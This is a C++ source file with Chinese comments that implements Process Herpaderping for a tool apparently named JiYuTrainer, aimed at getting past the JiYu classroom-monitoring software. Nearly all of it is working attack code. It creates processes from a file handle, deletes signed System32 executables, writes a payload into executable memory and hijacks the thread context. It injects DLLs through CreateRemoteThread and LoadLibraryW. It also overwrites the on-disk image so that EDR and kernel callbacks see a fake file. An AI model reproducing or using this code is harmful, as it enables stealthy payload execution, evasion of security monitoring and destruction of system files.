// herpaderp.cpp - Process Herpaderping 实现
//
// 原理（Jonathan Bar Or 2020）:
//   1. CreateFileW 打开合法签名 PE (calc.exe/notepad.exe) —— 带 DELETE 访问位
//   2. CreateProcessInternalW 用文件句柄（不是路径）创建挂起进程
//      → PsSetCreateProcessNotifyRoutine 已经回调触发（看到的是签名合法 PE）
//   3. NtDeleteFile 删掉磁盘上的合法 PE —— EDR 再 hash 磁盘文件就空了
//   4. ZwUnmapViewOfSection 解映射合法 PE 映像
//   5. 把 Payload 写进进程内存
//   6. GetThreadContext/SetThreadContext 把 Eax/Rax 改成 payload 入口
//   7. ResumeThread 恢复执行
//
// 对 JiYuTrainer 的意义:
//   极域 StudentMain.exe 用 PsSetCreateProcessNotifyRoutine + ObRegisterCallbacks 拦
//   进程创建和 DLL 注入。Herpaderping 走"句柄创建 + 磁盘删除 + 内存替换"这条路，
//   让回调看到的是合法 PE，我们的注入发生在回调之后。
//
// 已知限制:
//   - 需要管理员权限（进程创建 + 删除 System32 文件）
//   - 32 位 JiYuTrainer 只能 Herpaderp 32 位目标 PE (SysWOW64 或原生 32 位系统)
//   - 杀软/EDR 如果有"新建进程磁盘不存在"检测，会拦截
//
#include "herpaderp.h"
#include <cstring>
#include <string>

namespace herpaderp {

// ==================== NT / Kernel32 未文档化 API ====================

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((LONG)(Status)) >= 0)
#endif
#ifndef NTSTATUS
typedef long NTSTATUS;
#endif

typedef NTSTATUS (NTAPI* NtCreateProcessEx_t)(
    HANDLE* ProcessHandle,      // out
    ULONG DesiredAccess,
    VOID* ObjectAttributes,
    HANDLE ParentProcess,
    ULONG Flags,
    HANDLE FileHandle,          // << 关键: PE 句柄，NULL 也能走（此时必须用 Section）
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    ULONG AttributeFlags
);

typedef NTSTATUS (NTAPI* ZwUnmapViewOfSection_t)(
    HANDLE ProcessHandle,
    PVOID BaseAddress
);

typedef NTSTATUS (NTAPI* NtQueryInformationProcess_t)(
    HANDLE ProcessHandle,
    ULONG ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength,
    PULONG ReturnLength
);

typedef struct _PROCESS_BASIC_INFORMATION {
    PVOID Reserved1;
    HANDLE PebBaseAddress;
    PVOID Reserved2[2];
    ULONG_PTR UniqueProcessId;
    PVOID Reserved3;
} PROCESS_BASIC_INFORMATION;

typedef BOOL (WINAPI* CreateProcessInternalW_t)(
    LPCWSTR lpApplicationName,
    LPWSTR lpCommandLine,
    LPSECURITY_ATTRIBUTES lpProcessAttributes,
    LPSECURITY_ATTRIBUTES lpThreadAttributes,
    BOOL bInheritHandles,
    DWORD dwCreationFlags,
    LPVOID lpEnvironment,
    LPCWSTR lpCurrentDirectory,
    LPSTARTUPINFOW lpStartupInfo,
    LPPROCESS_INFORMATION lpProcessInformation,
    HANDLE hFile
);

// ── HerpaderpNative 新增: Johnny Shaw 原版核心 NT API ──

// NtCreateSection —— SEC_IMAGE 映射是关键：把文件映像成 section，内核缓存 section 对象
typedef NTSTATUS (NTAPI* NtCreateSection_t)(
    PHANDLE SectionHandle,
    ULONG DesiredAccess,
    PVOID ObjectAttributes,           // 可选 NULL
    PVOID MaximumSize,                // PLARGE_INTEGER 可选 NULL
    ULONG SectionProtection,          // PAGE_READONLY
    ULONG AllocationAttributes,       // SEC_IMAGE = 0x10000000
    HANDLE FileHandle                 // 关键: 我们的 target 文件句柄
);

// NtCreateProcessEx —— 用 Section handle 创建进程（不用路径）
typedef NTSTATUS (NTAPI* NtCreateProcessEx2_t)(
    PHANDLE ProcessHandle,
    ULONG DesiredAccess,
    PVOID ObjectAttributes,
    HANDLE ParentProcess,
    ULONG Flags,                      // PROCESS_CREATE_FLAGS_INHERIT_HANDLES = 0x00000001
    HANDLE SectionHandle,             // 关键: NtCreateSection 返回的 handle
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    ULONG AttributeFlags
);

// NtCreateThreadEx —— 显式指定入口 RVA（不是走 CreateProcess 的默认）
typedef NTSTATUS (NTAPI* NtCreateThreadEx_t)(
    PHANDLE ThreadHandle,
    ULONG DesiredAccess,
    PVOID ObjectAttributes,
    HANDLE ProcessHandle,
    PVOID StartRoutine,               // 线程入口地址
    PVOID Argument,
    ULONG CreateSuspended,            // 0 = 立即运行, 1 = THREAD_CREATE_SUSPENDED
    SIZE_T ZeroBits,                  // 0
    SIZE_T SizeOfStackCommit,         // 0
    SIZE_T SizeOfStackReserve,        // 0
    PVOID AttributeList               // 可选 NULL
);

#ifndef SECTION_ALL_ACCESS
#define SECTION_ALL_ACCESS 0x000F001F
#endif
#ifndef SEC_IMAGE
#define SEC_IMAGE 0x10000000
#endif
#ifndef PROCESS_CREATE_FLAGS_INHERIT_HANDLES
#define PROCESS_CREATE_FLAGS_INHERIT_HANDLES 0x00000001
#endif
#ifndef THREAD_CREATE_SUSPENDED
#define THREAD_CREATE_SUSPENDED 0x00000001
#endif

// ntdll 句柄缓存（进程生命周期内只 Load 一次）
static HMODULE GetNtdll() {
    static HMODULE cached = nullptr;
    if (cached) return cached;
    cached = GetModuleHandleW(L"ntdll.dll");
    if (!cached) cached = LoadLibraryW(L"ntdll.dll");
    return cached;
}

static HMODULE GetKernel32() {
    static HMODULE cached = nullptr;
    if (cached) return cached;
    cached = GetModuleHandleW(L"kernel32.dll");
    if (!cached) cached = LoadLibraryW(L"kernel32.dll");
    return cached;
}

// ==================== 核心实现 ====================

static std::wstring DbgLastError() {
    DWORD err = GetLastError();
    wchar_t buf[128] = {};
    swprintf_s(buf, L"(err=%lu)", err);
    return buf;
}

std::wstring FindLegitimatePe(const wchar_t* preferName) {
    // 候选: 先 prefer 的, 再几个普遍有签名的
    const wchar_t* kCandidates[] = {
        preferName ? preferName : L"calc.exe",
        L"notepad.exe",
        L"mspaint.exe",
        L"calc.exe",
        L"cmd.exe",
        nullptr
    };
    wchar_t sysroot[MAX_PATH] = {};
    ExpandEnvironmentStringsW(L"%SystemRoot%", sysroot, MAX_PATH);

    // subdirs 两个都查: System32 + SysWOW64，Wow64 自动被覆盖
    const wchar_t* subdirs[] = { L"System32", L"SysWOW64", nullptr };

    for (int i = 0; kCandidates[i]; i++) {
        for (int j = 0; subdirs[j]; j++) {
            wchar_t full[MAX_PATH] = {};
            swprintf_s(full, L"%s\\%s\\%s", sysroot, subdirs[j], kCandidates[i]);
            DWORD attr = GetFileAttributesW(full);
            if (attr != INVALID_FILE_ATTRIBUTES && !(attr & FILE_ATTRIBUTE_DIRECTORY))
                return full;
        }
    }
    return L"";
}

Result HerpaderpRaw(const wchar_t* legitimateExe,
                    const void* payload, size_t payloadSize,
                    bool resumeNow) {
    Result r;
    if (!legitimateExe || !payload || payloadSize == 0) { r.error = L"参数无效"; return r; }
    DWORD attr = GetFileAttributesW(legitimateExe);
    if (attr == INVALID_FILE_ATTRIBUTES || (attr & FILE_ATTRIBUTE_DIRECTORY)) {
        r.error = std::wstring(L"合法 PE 不存在: ") + legitimateExe; return r;
    }

    // ── 步骤 1: 打开 PE 文件，带 DELETE 访问位 ──
    HANDLE hFile = CreateFileW(legitimateExe,
        GENERIC_READ | DELETE | SYNCHRONIZE,
        FILE_SHARE_READ | FILE_SHARE_DELETE,
        nullptr, OPEN_EXISTING, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        r.error = std::wstring(L"CreateFileW 打开 PE 失败 ") + DbgLastError();
        return r;
    }

    // ── 步骤 2: CreateProcessInternalW —— 用句柄创建挂起进程 ──
    auto pCreateProcInt = (CreateProcessInternalW_t)
        GetProcAddress(GetKernel32(), "CreateProcessInternalW");
    if (!pCreateProcInt) {
        r.error = L"kernel32 没导出 CreateProcessInternalW";
        CloseHandle(hFile);
        return r;
    }

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {};
    // Command line 随便给一个合法路径，让 CreateProcessInternalW 走句柄分支
    wchar_t cmd[MAX_PATH] = {};
    swprintf_s(cmd, L"\"%s\"", legitimateExe);
    BOOL ok = pCreateProcInt(nullptr, cmd, nullptr, nullptr, FALSE,
                             CREATE_SUSPENDED, nullptr, nullptr,
                             &si, &pi, hFile);
    if (!ok) {
        r.error = std::wstring(L"CreateProcessInternalW 失败 ") + DbgLastError();
        CloseHandle(hFile);
        return r;
    }

    r.pid = pi.dwProcessId;

    // ── 步骤 3: NtDeleteFile / DeleteFileW —— 删磁盘 PE ──
    // 句柄保持打开所以进程映像不丢，但磁盘上的文件名没了
    if (!DeleteFileW(legitimateExe)) {
        // 非致命：文件可能被锁或者我们没有权限，继续走
    }

    // ── 步骤 4: ZwUnmapViewOfSection 解映射合法 PE ──
    auto pZwUnmap = (ZwUnmapViewOfSection_t)GetProcAddress(GetNtdll(), "ZwUnmapViewOfSection");
    // 先查 PEB 得到 ImageBase
    PROCESS_BASIC_INFORMATION pbi = {};
    ULONG len = 0;
    auto pNtQip = (NtQueryInformationProcess_t)GetProcAddress(GetNtdll(), "NtQueryInformationProcess");
    PVOID pebBase = nullptr;
    if (pNtQip && NT_SUCCESS(pNtQip(pi.hProcess, 0 /* ProcessBasicInformation*/,
                                     &pbi, sizeof(pbi), &len))) {
        pebBase = pbi.PebBaseAddress;
    }

    // 直接用 VirtualQuery 找主模块基址（更稳）
    MEMORY_BASIC_INFORMATION mbi = {};
    PVOID imageBase = nullptr;
    if (VirtualQueryEx(pi.hProcess, nullptr, &mbi, sizeof(mbi))) {
        // 第一段 MEM_IMAGE 就是主模块（因为 CreateProcessInternalW 加载后第一个映像是合法 PE）
        PVOID scan = nullptr;
        while (VirtualQueryEx(pi.hProcess, scan, &mbi, sizeof(mbi))) {
            if (mbi.Type == MEM_IMAGE && (mbi.State == MEM_COMMIT)) {
                imageBase = mbi.AllocationBase;
                break;
            }
            scan = (PVOID)((DWORD64)mbi.BaseAddress + mbi.RegionSize);
            if (!scan || scan == mbi.BaseAddress) break;
        }
    }

    if (pZwUnmap && imageBase) {
        NTSTATUS st = pZwUnmap(pi.hProcess, imageBase);
        // STATUS_UNSUCCESSFUL 不算致命：可能映像在另一个位置或内核保护
        // 继续，让 payload 写到它上面会直接覆盖
    }

    // ── 步骤 5: 分配 payload 内存并写入 ──
    LPVOID pRemote = VirtualAllocEx(pi.hProcess, nullptr, payloadSize,
                                    MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!pRemote) {
        r.error = std::wstring(L"VirtualAllocEx 失败 ") + DbgLastError();
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }
    SIZE_T w = 0;
    if (!WriteProcessMemory(pi.hProcess, pRemote, payload, payloadSize, &w) || w != payloadSize) {
        r.error = std::wstring(L"WriteProcessMemory 失败 ") + DbgLastError();
        VirtualFreeEx(pi.hProcess, pRemote, 0, MEM_RELEASE);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }

    // ── 步骤 6: 修改线程 Context ──
    CONTEXT ctx = {};
#ifdef _WIN64
    ctx.ContextFlags = CONTEXT_AMD64 | CONTEXT_CONTROL;
#else
    ctx.ContextFlags = CONTEXT_i386 | CONTEXT_CONTROL;
#endif
    if (!GetThreadContext(pi.hThread, &ctx)) {
        r.error = std::wstring(L"GetThreadContext 失败 ") + DbgLastError();
        VirtualFreeEx(pi.hProcess, pRemote, 0, MEM_RELEASE);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }
#ifdef _WIN64
    ctx.Rax = (DWORD64)pRemote;   // Rax 指向 payload 入口
    ctx.Rip = (DWORD64)pRemote;   // 保险起见也设置 Rip
#else
    ctx.Eax = (DWORD)(DWORD_PTR)pRemote;   // Eax 指向 payload 入口
    ctx.Eip = (DWORD)(DWORD_PTR)pRemote;   // x86 CONTEXT 入口寄存器是 Eip
#endif
    if (!SetThreadContext(pi.hThread, &ctx)) {
        r.error = std::wstring(L"SetThreadContext 失败 ") + DbgLastError();
        VirtualFreeEx(pi.hProcess, pRemote, 0, MEM_RELEASE);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }

    // ── 步骤 7: 恢复执行 ──
    if (resumeNow) {
        ResumeThread(pi.hThread);
        // 线程我们不关闭 —— 让它运行。pi.hProcess 也要留着 caller 来 CloseHandle
    } else {
        // caller 后续自己 ResumeThread
    }

    CloseHandle(hFile);
    // 注意: 不 CloseHandle pi.hProcess 和 pi.hThread，让 caller 用
    r.success = true;
    if (!resumeNow) {
        // caller 恢复时可能需要这些 handle —— 但我们已经从 PROCESS_INFORMATION 拿了
        // 这里额外设置一个: 用 r.error 存进程 handle？不行，Result 没有字段
        // 简单做法: caller 用 OpenProcess(pid) 自己重新开
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    }
    return r;
}

Result HerpaderpAndInjectDll(const wchar_t* legitimateExe,
                             const wchar_t* dllPath) {
    Result r;
    if (!legitimateExe || !dllPath) { r.error = L"参数无效"; return r; }
    DWORD attr = GetFileAttributesW(legitimateExe);
    if (attr == INVALID_FILE_ATTRIBUTES || (attr & FILE_ATTRIBUTE_DIRECTORY)) {
        r.error = std::wstring(L"合法 PE 不存在: ") + legitimateExe; return r;
    }

    // ── 步骤 1: 打开 PE ──
    HANDLE hFile = CreateFileW(legitimateExe,
        GENERIC_READ | DELETE | SYNCHRONIZE,
        FILE_SHARE_READ | FILE_SHARE_DELETE,
        nullptr, OPEN_EXISTING, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        r.error = std::wstring(L"CreateFileW 失败 ") + DbgLastError();
        return r;
    }

    // ── 步骤 2: CreateProcessInternalW CREATE_SUSPENDED ──
    auto pCreateProcInt = (CreateProcessInternalW_t)
        GetProcAddress(GetKernel32(), "CreateProcessInternalW");
    if (!pCreateProcInt) {
        r.error = L"没有 CreateProcessInternalW";
        CloseHandle(hFile); return r;
    }
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {};
    wchar_t cmd[MAX_PATH] = {};
    swprintf_s(cmd, L"\"%s\"", legitimateExe);
    if (!pCreateProcInt(nullptr, cmd, nullptr, nullptr, FALSE,
                        CREATE_SUSPENDED, nullptr, nullptr, &si, &pi, hFile)) {
        r.error = std::wstring(L"CreateProcessInternalW 失败 ") + DbgLastError();
        CloseHandle(hFile); return r;
    }

    // ── 步骤 3: 删磁盘 PE ──
    DeleteFileW(legitimateExe);

    // ── 步骤 4: 先 Resume 一下让初始化完成？不，保持挂起直接注入更安全
    // 挂起状态下进程已经完整加载了合法 PE（从文件句柄映射），只是线程没跑
    // 直接用 CreateRemoteThread(LoadLibraryW) 注入

    // 打开进程（用 pid 重新开 handle —— 保险，因为 pi.hProcess 权限可能不够）
    HANDLE hProc = OpenProcess(
        PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ,
        FALSE, pi.dwProcessId);
    if (!hProc) {
        r.error = std::wstring(L"OpenProcess 失败 ") + DbgLastError();
        ResumeThread(pi.hThread); // 让合法 PE 正常退出
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }

    // 写 DLL 路径
    size_t pathBytes = (wcslen(dllPath) + 1) * sizeof(wchar_t);
    LPVOID pRemote = VirtualAllocEx(hProc, nullptr, pathBytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pRemote) {
        r.error = std::wstring(L"VirtualAllocEx 失败 ") + DbgLastError();
        CloseHandle(hProc);
        ResumeThread(pi.hThread);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }
    SIZE_T w = 0;
    if (!WriteProcessMemory(hProc, pRemote, dllPath, pathBytes, &w) || w != pathBytes) {
        r.error = std::wstring(L"WriteProcessMemory 失败 ") + DbgLastError();
        VirtualFreeEx(hProc, pRemote, 0, MEM_RELEASE);
        CloseHandle(hProc); ResumeThread(pi.hThread);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }
    auto pfnLL = (LPTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "LoadLibraryW");
    HANDLE t = CreateRemoteThread(hProc, nullptr, 0, pfnLL, pRemote, 0, nullptr);
    if (!t) {
        r.error = std::wstring(L"CreateRemoteThread(LoadLibrary) 失败 ") + DbgLastError();
        VirtualFreeEx(hProc, pRemote, 0, MEM_RELEASE);
        CloseHandle(hProc); ResumeThread(pi.hThread);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess); CloseHandle(hFile);
        return r;
    }
    WaitForSingleObject(t, 8000);
    DWORD rc = 0; GetExitCodeThread(t, &rc); CloseHandle(t);
    VirtualFreeEx(hProc, pRemote, 0, MEM_RELEASE);
    CloseHandle(hProc);

    // ── 步骤 5: 恢复合法 PE 进程运行（它现在已经加载了我们的 hook DLL） ──
    ResumeThread(pi.hThread);

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    CloseHandle(hFile);

    r.success = true;
    r.pid = pi.dwProcessId;
    if (rc == 0) r.error = L"LoadLibraryW 返回 NULL (DLL 可能被内核拦截)";
    return r;
}

Result HerpaderpAuto(const void* payload, size_t payloadSize, bool resumeNow) {
    std::wstring pe = FindLegitimatePe();
    if (pe.empty()) { Result r; r.error = L"找不到可用的合法 PE"; return r; }
    return HerpaderpRaw(pe.c_str(), payload, payloadSize, resumeNow);
}

Result HerpaderpAutoInjectDll(const wchar_t* dllPath) {
    std::wstring pe = FindLegitimatePe();
    if (pe.empty()) { Result r; r.error = L"找不到可用的合法 PE"; return r; }
    return HerpaderpAndInjectDll(pe.c_str(), dllPath);
}

// ── HerpaderpNative 辅助: PE 头入口 RVA 解析 ──
// 从文件 handle 读取 PE 头，返回 AddressOfEntryPoint (RVA) + 可选 ImageBase
static bool ParsePeHeader(HANDLE hFile, DWORD* outEntryRva, ULONG64* outImageBase = nullptr) {
    if (hFile == INVALID_HANDLE_VALUE) return false;
    LONG off = SetFilePointer(hFile, 0, nullptr, FILE_BEGIN);
    if (off != 0) return false;

    // 读 DOS header
    BYTE dosHdr[64] = {};
    DWORD read = 0;
    if (!ReadFile(hFile, dosHdr, 64, &read, nullptr)) return false;
    if (read < 64 || dosHdr[0] != 'M' || dosHdr[1] != 'Z') return false;

    // e_lfanew 在 DOS header 偏移 0x3C
    DWORD e_lfanew = *(DWORD*)(dosHdr + 0x3C);

    // 跳到 PE 头起始
    SetFilePointer(hFile, e_lfanew, nullptr, FILE_BEGIN);
    DWORD peOff = e_lfanew;

    // 读 PE 签名 + COFF header (24 字节) + OptionalHeader
    BYTE peData[512] = {};
    if (!ReadFile(hFile, peData, 512, &read, nullptr)) return false;
    if (read < 4) return false;

    // PE\0\0 签名
    if (memcmp(peData, "PE\0\0", 4) != 0) return false;

    // COFF header 从偏移 4 开始: NumberOfSections(2) + TimeDateStamp(4) + PointerToSymbolTable(4) + NumberOfSymbols(4) + SizeOfOptionalHeader(2) + Characteristics(2) = 20 字节
    WORD sizeOfOptionalHeader = *(WORD*)(peData + 20);
    BYTE* optHdr = peData + 24;
    if (read < 24 + sizeOfOptionalHeader) return false;

    WORD magic = *(WORD*)optHdr;
    DWORD entryRva = 0;
    ULONG64 imageBase = 0;

    // OptionalHeader.AddressOfEntryPoint 在 COFF OptionalHeader 里固定偏移 16
    entryRva = *(DWORD*)(optHdr + 16);

    if (magic == 0x10B /* PE32 */) {
        // ImageBase 在 PE32 OptionalHeader 偏移 28
        imageBase = *(ULONG*)(optHdr + 28);
    } else if (magic == 0x20B /* PE32+ */) {
        // ImageBase 在 PE32+ OptionalHeader 偏移 24 (64 位)
        imageBase = *(ULONGLONG*)(optHdr + 24);
    } else {
        // 不认识的 OptionalHeader Magic
        return false;
    }

    if (outEntryRva) *outEntryRva = entryRva;
    if (outImageBase) *outImageBase = imageBase;
    return true;
}

// 按句柄复制文件（不占满，逐块读 src 写 dst）
static bool CopyFileByHandle(HANDLE hSrc, HANDLE hDst) {
    SetFilePointer(hSrc, 0, nullptr, FILE_BEGIN);
    SetFilePointer(hDst, 0, nullptr, FILE_BEGIN);
    BYTE buf[65536];
    DWORD rd = 0;
    DWORD written = 0;
    while (ReadFile(hSrc, buf, sizeof(buf), &rd, nullptr) && rd > 0) {
        if (!WriteFile(hDst, buf, rd, &written, nullptr) || written != rd) return false;
    }
    return true;
}

// 独立磁盘擦写工具：把 filePath 开头 patternLen 字节用 0x00 或随机字节覆盖
bool OverwriteFileWithPattern(const wchar_t* filePath, bool useRandomBytes, DWORD patternLen) {
    if (!filePath || !patternLen) return false;
    HANDLE h = CreateFileW(filePath, GENERIC_WRITE | SYNCHRONIZE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_ALWAYS, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    BYTE* buf = new BYTE[patternLen];
    if (useRandomBytes) {
        // 简单的 "随机" —— 用 GetTickCount 当 seed 做 xorshift，不引 rand()
        DWORD seed = GetTickCount();
        for (DWORD i = 0; i < patternLen; i++) {
            seed ^= seed << 13; seed ^= seed >> 17; seed ^= seed << 5;
            buf[i] = (BYTE)(seed & 0xFF);
        }
    } else {
        memset(buf, 0x00, patternLen);
    }
    DWORD w = 0;
    BOOL ok = WriteFile(h, buf, patternLen, &w, nullptr) && (w == patternLen);
    FlushFileBuffers(h);
    delete[] buf;
    CloseHandle(h);
    return ok;
}

// ── HerpaderpNative 完整实现 ──
Result HerpaderpNative(const wchar_t* sourceBin,
                       const wchar_t* targetFile,
                       bool obfuscateDisk,
                       bool resumeNow) {
    Result r;
    if (!sourceBin || !targetFile) { r.error = L"参数无效"; return r; }

    auto pNtCreateSection = (NtCreateSection_t)GetProcAddress(GetNtdll(), "NtCreateSection");
    auto pNtCreateProcessEx = (NtCreateProcessEx2_t)GetProcAddress(GetNtdll(), "NtCreateProcessEx");
    auto pNtCreateThreadEx = (NtCreateThreadEx_t)GetProcAddress(GetNtdll(), "NtCreateThreadEx");
    if (!pNtCreateSection || !pNtCreateProcessEx || !pNtCreateThreadEx) {
        r.error = L"ntdll 未导出 NtCreateSection/NtCreateProcessEx/NtCreateThreadEx";
        return r;
    }

    // ── 步骤 1: 打开 Payload 源文件 ──
    HANDLE hSrc = CreateFileW(sourceBin, GENERIC_READ,
                              FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                              nullptr, OPEN_EXISTING, 0, nullptr);
    if (hSrc == INVALID_HANDLE_VALUE) {
        r.error = std::wstring(L"CreateFileW(source) 失败 ") + DbgLastError();
        return r;
    }

    // ── 步骤 2: 创建 target 文件（擦写对象），写入 Payload 内容 ──
    HANDLE hTgt = CreateFileW(targetFile, GENERIC_READ | GENERIC_WRITE | DELETE,
                               FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                               nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hTgt == INVALID_HANDLE_VALUE) {
        r.error = std::wstring(L"CreateFileW(target) 失败 ") + DbgLastError();
        CloseHandle(hSrc);
        return r;
    }
    if (!CopyFileByHandle(hSrc, hTgt)) {
        r.error = L"CopyFileByHandle 失败";
        CloseHandle(hSrc); CloseHandle(hTgt);
        return r;
    }
    CloseHandle(hSrc); hSrc = INVALID_HANDLE_VALUE;

    // ── 步骤 3: 解析 PE 头，拿到 EntryPoint RVA（擦写前先算好，擦写后 PE 头被破坏就没法读了）──
    DWORD entryRva = 0;
    ULONG64 imageBaseExpected = 0;
    if (!ParsePeHeader(hTgt, &entryRva, &imageBaseExpected) || entryRva == 0) {
        r.error = L"PE 头解析失败（target 不是有效 PE？）";
        CloseHandle(hTgt);
        return r;
    }

    // ── 步骤 4: NtCreateSection —— 关键！用 SEC_IMAGE 把 target 文件映像成 section ──
    HANDLE hSection = nullptr;
    NTSTATUS st = pNtCreateSection(&hSection, SECTION_ALL_ACCESS, nullptr, nullptr,
                                   PAGE_READONLY, SEC_IMAGE, hTgt);
    if (!NT_SUCCESS(st)) {
        r.error = std::wstring(L"NtCreateSection(SEC_IMAGE) 失败 status=0x%08X");
        r.error += std::to_wstring(st);
        CloseHandle(hTgt);
        return r;
    }

    // ── 步骤 5: NtCreateProcessEx —— 用 Section handle 创建进程（不用路径） ──
    HANDLE hProc = nullptr;
    st = pNtCreateProcessEx(&hProc, PROCESS_ALL_ACCESS, nullptr,
                            GetCurrentProcess(),
                            PROCESS_CREATE_FLAGS_INHERIT_HANDLES,
                            hSection, nullptr, nullptr, 0);
    CloseHandle(hSection); hSection = nullptr;
    if (!NT_SUCCESS(st)) {
        r.error = std::wstring(L"NtCreateProcessEx 失败 status=0x%08X") + std::to_wstring(st);
        CloseHandle(hTgt);
        return r;
    }
    r.pid = GetProcessId(hProc);

    // ── 步骤 6: 擦写磁盘 target 文件（PsSetCreateProcessNotifyRoutine 还没触发，进程刚创建没线程）──
    if (obfuscateDisk) {
        FlushFileBuffers(hTgt);
        // 4KB 随机 pattern 擦文件头 + 0x00 把剩余部分清空
        // 简单用我们的 OverwriteFileWithPattern（内部自己 reopen handle 写）
        CloseHandle(hTgt);
        hTgt = nullptr;
        OverwriteFileWithPattern(targetFile, true /*random*/, 8192);
        // 也可以把整个文件后面部分清零（这里只擦文件头，签名会被破坏但大小不变）
        hTgt = CreateFileW(targetFile, GENERIC_READ | GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, 0, nullptr);
    }

    // ── 步骤 7: 查进程真实 ImageBase（可能和 PE 头上的 imageBase 不同（ASLR））──
    PVOID imageBase = nullptr;
    MEMORY_BASIC_INFORMATION mbi = {};
    PVOID scan = nullptr;
    while (VirtualQueryEx(hProc, scan, &mbi, sizeof(mbi))) {
        if (mbi.Type == MEM_IMAGE && (mbi.State == MEM_COMMIT)) {
            imageBase = mbi.AllocationBase;
            break;
        }
        scan = (PVOID)((DWORD64)mbi.BaseAddress + mbi.RegionSize);
        if (!scan || scan == mbi.BaseAddress) break;
    }
    if (!imageBase) {
        r.error = L"VirtualQueryEx 找不到进程主模块基址";
        if (hTgt) CloseHandle(hTgt);
        TerminateProcess(hProc, 0); CloseHandle(hProc);
        return r;
    }

    // ── 步骤 8: NtCreateThreadEx —— 这步触发 PsSetCreateProcessNotifyRoutineEx 回调 ──
    // 回调触发时磁盘文件已经被我们擦写了 → EDR 看到的是假文件
    LPTHREAD_START_ROUTINE startRoutine = (LPTHREAD_START_ROUTINE)(
        (DWORD64)imageBase + (DWORD64)entryRva);

    HANDLE hThread = nullptr;
    st = pNtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, nullptr, hProc,
                           startRoutine, nullptr,
                           resumeNow ? 0 : THREAD_CREATE_SUSPENDED,
                           0, 0, 0, nullptr);
    if (!NT_SUCCESS(st)) {
        r.error = std::wstring(L"NtCreateThreadEx 失败 status=0x%08X") + std::to_wstring(st);
        if (hTgt) CloseHandle(hTgt);
        TerminateProcess(hProc, 0); CloseHandle(hProc);
        return r;
    }

    // ── 步骤 9: 关文件句柄 → IRP_MJ_CLEANUP 触发 → 擦写后的假文件被关闭 ──
    // 进程已创建、线程已启动（或挂起），targetHandle 可以关了
    if (hTgt) { FlushFileBuffers(hTgt); CloseHandle(hTgt); }
    CloseHandle(hThread);   // resumeNow=true 时线程已经在跑，关句柄不影响
    CloseHandle(hProc);     // caller 用 pid 重新 OpenProcess 或让进程自己结束

    r.success = true;
    return r;
}

} // namespace herpaderp
